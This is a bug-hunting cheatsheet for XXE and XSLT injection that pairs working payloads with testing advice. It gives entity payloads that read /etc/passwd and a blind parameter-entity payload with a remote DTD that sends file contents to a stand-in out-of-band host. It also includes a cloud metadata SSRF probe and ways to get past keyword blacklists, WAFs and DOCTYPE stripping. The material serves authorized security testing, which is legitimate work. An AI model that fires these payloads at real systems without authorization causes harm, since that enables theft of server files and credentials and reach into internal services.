<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# XXE and XSLT injection payload cheatsheet

## When to use

XML parsers sit behind SOAP and WSDL, SAML and SSO, RSS and Atom ingestion,
XML-RPC, document converters, SVG and Office uploads, and JSON APIs that also
accept XML. XSLT is the same trust mistake with a stylesheet syntax.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| In-band XML body | `<!ENTITY xxe SYSTEM "file:///etc/passwd">` | File bytes appear in a node |
| Blind XML | Parameter entity plus remote DTD | DNS or HTTP callback from parser |
| JSON endpoint | Swap `application/json` for `application/xml` | XML parse error or parent-aware 200 |
| DOCTYPE stripped | XInclude `xi:include parse="text"` | File content inline |
| SVG, DOCX, XLSX upload | DOCTYPE inside an XML part | OOB hit or inline file read |
| Error-based | Local DTD repurpose | Target bytes in the error |
| XSLT | `xsl:value-of` with `document()` | File data or callback |

## Canary

Send `<!ENTITY canary "bf71337">` as `&canary;`. Reflection shows the literal
`&canary;`; only an expanding parser shows `bf71337`. Use a unique DTD path.

## Minimal payloads

```xml
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>
```

```xml
<!DOCTYPE r [<!ENTITY % f SYSTEM "file:///etc/passwd">
<!ENTITY % d SYSTEM "http://bf71337.oob.example/d.dtd">%d;]><r/>
```

Remote DTD `d.dtd`:

```xml
<!ENTITY % f SYSTEM "file:///etc/passwd">
<!ENTITY % e "<!ENTITY send SYSTEM 'http://bf71337.oob.example/?%f;'>">
%e;
```

XInclude when DOCTYPE is unavailable:

```xml
<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></r>
```

SSRF proof: `http://169.254.169.254/latest/meta-data/`. Read only enough to prove reach.

## Encoding and bypasses

| Blocked | Variant |
|---|---|
| keyword blacklist | mixed case `<!DoCtYpE`, split with comments |
| general entities | parameter entities `%xxe;` |
| DOCTYPE | XInclude, or SVG and SOAP CDATA wrappers |
| `file://` | `php://filter/convert.base64-encode/resource=...`, `netdoc:///`, `jar:file:///` |
| plain text WAF | UTF-16 body with BOM, charset tricks |
| JSON only | `Content-Type: application/xml` or `application/json; charset=xml` |
| egress blocked | error-based local DTD repurposing |
| OOXML recompression | repack with `zip -u` to keep a valid archive |

## Confirmation

Impact is file content, an internal HTTP response, or a callback carrying data
from the expansion, not a parser error. Control: the same request without the
entity, plus the `&canary;` probe. No internal expansion means no SYSTEM read.

## False positives and traps

1. Raw-body reflection shows `DOCTYPE` but `&xxe;` never resolves.
2. Internal entity expansion with external fetch disabled is not file read.
3. A DNS hit can come from a scanner or prefetcher; correlate source and path.
4. HTTP returns only the first line of multi-line files; use PHP filter or FTP.
5. Billion-laughs is a DoS payload, out of scope for non-destructive testing.
6. Office uploads may be re-encoded or stripped before parsing; verify arrival.

## Write-back

```bash
hx coverage set --class xxe --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

A new endpoint goes to `hx op add --method <M> --url '<URL>' --auth <identity>`.
Medium or above: `hx finding add ...` then `hx report new --finding <F-ID>`.
